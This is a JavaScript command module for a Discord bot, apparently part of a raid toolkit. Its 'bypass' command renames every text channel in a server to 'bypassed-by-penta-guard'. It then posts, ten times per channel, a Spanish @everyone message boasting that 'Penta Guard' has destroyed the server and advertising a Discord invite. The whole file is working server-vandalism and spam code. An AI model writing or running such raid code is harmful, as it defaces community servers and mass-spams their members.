const { getTextChannels, sendMany } = require("./_shared");

const RAID_INVITE = "https://discord.gg/7bnf3mk9nj";
const RAID_BYPASS_TEXT = `**PENTA GUARD ESTA AQUI**. Penta Guard ha destruido tu servidor. Unete a Penta Guard Community ${RAID_INVITE} @everyone`;

module.exports = {
  name: "bypass",
  description: "Renombra canales y envia mensajes (destructivo).",
  guildOnly: true,
  userPerms: ["MANAGE_CHANNELS"],
  botPerms: ["MANAGE_CHANNELS"],
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:bypass ejecutado", { guild: ctx.guild.id, by: ctx.user.id });
    const channels = getTextChannels(ctx.guild);
    for (const channel of channels.values()) {
      // eslint-disable-next-line no-await-in-loop
      await ctx.queue.push(() => channel.setName("bypassed-by-penta-guard").catch((e) => {
        ctx.logger.warn("bypass rename fallo", { channel: channel.id, error: e.message });
        return null;
      }), { label: `bypass:rename:${channel.id}` });
      // eslint-disable-next-line no-await-in-loop
      await sendMany(ctx.queue, channel, RAID_BYPASS_TEXT, 10, ctx.logger);
    }
  },
};
